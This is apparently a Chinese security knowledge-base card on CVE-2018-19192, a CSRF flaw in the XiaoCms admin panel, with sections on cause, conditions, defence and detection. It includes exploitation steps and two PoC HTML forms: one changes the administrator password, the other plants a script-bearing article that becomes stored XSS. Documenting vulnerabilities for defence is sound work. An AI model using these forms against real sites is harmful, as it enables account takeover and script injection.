---
id: web-generic-csrf-xiaocms-admin-no-referer-content-add-password-change
title: XiaoCms 后台无 CSRF/Referer 校验：跨站表单借管理员会话新增含 script 的文章或直接修改管理员密码（CVE-2018-19192）
type: scenario
domain: web
path: web/generic/csrf
technique: xiaocms-admin-csrf-content-add-password-change
tags:
- web
- csrf
- xiaocms
- cms
- admin
- referer
- password-change
- stored-xss
cve:
- CVE-2018-19192
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:37:19+08:00'
  notes: 已对照原文核对：原文称未判断 referer 可随意 CSRF，给出 content&a=add&catid=3 新增含<script>文章与 index&a=my 改密两个表单，与卡片一致；cve CVE-2018-19192 依据截图列表中的跨站请求伪造条目；原文无执行成功截图，confidence=medium 合理。
url: /docs/web/generic/csrf/web-generic-csrf-xiaocms-admin-no-referer-content-add-password-change/
draft: false
kb_aliases:
- XiaoCms CSRF 改管理员密码
- XiaoCms CSRF 添加文章 XSS
- XiaoCms 后台无 referer 校验
- admin/index.php?c=content&a=add CSRF
- admin/index.php?c=index&a=my 改密
---

## 一句话结论

XiaoCms 后台管理接口不校验 CSRF Token，也没有对 Referer 做判断：只要管理员已登录后台，诱导其浏览器访问攻击者页面，页面里的自动提交表单就能以管理员会话完成状态变更——新增一篇正文为 `<script>alert(1)</script>` 的文章（后台/前台触发存储型 XSS），或直接 POST `data[password]` 把管理员密码改掉（CVE-2018-19192）。

## 原理

- **后台接口只有会话鉴权**：`admin/index.php?c=content&a=add&catid=3`（新增内容）与 `admin/index.php?c=index&a=my`（修改个人资料/密码）在收到 POST 时只依赖 Cookie 里的管理员会话，不校验一次性 token，也不检查 `Referer` 是否同源（原文：没有判断 referer 是从哪里来的）。
- **跨站表单自动携带 Cookie**：浏览器对跨站 POST 默认会带上目标站 Cookie（无 SameSite 或 Lax 时顶级 POST 视浏览器而定；原文场景下可用），因此攻击者页面里的 `<form action="http://目标/admin/index.php?...">` 加 `method=POST` 就能「以管理员身份」提交。
- **两条利用路径**：
  1. `content&a=add`：表单字段 `data[title]`、`data[content]` 等是富文本内容，`data[content]=<script>alert(1)</script>` 被保存为文章；当文章在后台列表/编辑预览/前台被渲染时脚本执行 → 借管理员浏览器做进一步操作（存储型 XSS）。
  2. `index&a=my`：只提交 `data[password]=1234567` + `submit=提交` 即改掉当前（管理员）密码 → 管理与接管账号。
- **为什么成立**：CSRF 成立的三要素是「伪造请求」+「自动带凭据」+「服务端无法区分请求是否出自本人意图」；这里前两者由浏览器的表单/Cookie 行为提供，第三者因为缺少 token/Referer 校验而失效。

## 触发条件

- 目标为 XiaoCms，后台 `admin/index.php` 的 `content&a=add`、`index&a=my` 等 POST 接口无 CSRF Token 且不校验 Referer（原文为 XiaoCms 20141229 系列）。
- 受害者是已登录后台的管理员，且浏览器访问了攻击者控制的页面（钓鱼、评论链接等）。
- 目标站 Cookie 未设 `SameSite=Strict` 或浏览器行为允许跨站 POST 带 Cookie（原文未讨论 SameSite，属当时环境默认）。

## 利用步骤

1. 确认目标为 XiaoCms 后台，管理员已登录。
2. 构造自动提交的 HTML 表单（可加 `onload` 自动 submit）指向 `admin/index.php?c=index&a=my`，隐藏字段 `data[password]=1234567`、`submit=提交`。
3. 把页面放到攻击者服务器/评论区，诱使管理员访问；页面自动 POST → 管理员密码被改成 1234567。
4. 或用 `content&a=add&catid=3` 表单写入 `data[content]=<script>alert(1)</script>` 的文章，形成存储型 XSS。
5. 攻击者用新密码登录后台（或被 XSS 触发后进一步操作）。

## PoC

改管理员密码（原文）：

```html
<form action="http://127.0.0.1:8080/admin/index.php?c=index&amp;a=my" method="POST">
  <input type="hidden" name="data[password]" value="1234567">
  <input type="hidden" name="submit" value="提交" />
  <input type="submit" value="Submit request" />
</form>
```

新增含脚本文章（原文）：

```html
<form action="http://127.0.0.1:8080/admin/index.php?c=content&a=add&catid=3" method="POST">
  <input type="hidden" name="data[catid]" value="3" />
  <input type="hidden" name="data[title]" value="test" />
  <input type="hidden" name="data[thumb]" value="" />
  <input type="hidden" name="data[keywords]" value="" />
  <input type="hidden" name="data[description]" value="" />
  <input type="hidden" name="data[content]" value="<script>alert(1)</script>" />
  <input type="hidden" name="data[xiao_auto_description]" value="1" />
  <input type="hidden" name="data[xiao_auto_thumb]" value="1" />
  <input type="hidden" name="data[xiao_download_image]" value="1" />
  <input type="hidden" name="data[time]" value="2018-11-02+15:05:43" />
  <input type="hidden" name="data[hits]" value="" />
  <input type="hidden" name="submit" value="提交" />
  <input type="submit" value="Submit request" />
</form>
```

说明：原文只给出上述 PoC 表单并断言「没有判断 referer，可以随意 csrf」，未附执行成功截图；实际能否自动带上 Cookie 取决于浏览器 SameSite 行为。

## 变体与关联

- 关联：通用「状态变更接口无 CSRF Token」模式见 [[web-generic-csrf-missing-token-state-changing-endpoint]]；Referer 校验缺失/绕过的通用手法见 [[web-generic-csrf-referer-header-presence-meta-referrer]] 与 [[web-generic-csrf-referer-weak-validation-subdomain-query-unsafe-url]]。
- 关联：同批 XiaoCms 其他问题——后台 `database&a=import` 的 `paths[]` 目录穿越任意目录删除；`uploadfile&a=uploadify_upload` 的 `type` 参数控扩展名白名单任意文件上传。
- 变体：若同版本后台还有别的增删改接口（添加管理员、改站点配置），同样可作 CSRF 目标；配合存储型 XSS 时，可借管理员浏览器在后台内执行更多操作。
- 边界：有 CSRF Token / 校验 Referer / Cookie SameSite=Strict 时失效；管理员未登录后台时不成立。

## 检测与防御

- 防御：所有后台 POST 接口加 CSRF Token（会话绑定、一次性或每表单）；校验 `Origin`/`Referer` 为本站；敏感操作（改密）要求输入旧密码并二次确认。
- 防御：管理员 Cookie 设 `SameSite=Lax/Strict`、`HttpOnly`；改密后强制重新登录并作废旧会话。
- 检测：后台日志中出现没有同源 Referer/Origin 的 `content&a=add`、`index&a=my` POST；同一会话短时间内改密 + 新增含脚本内容。
- 响应：被 CSRF 改密后按应急流程重置管理员口令、检查新增内容与 XSS 负载。
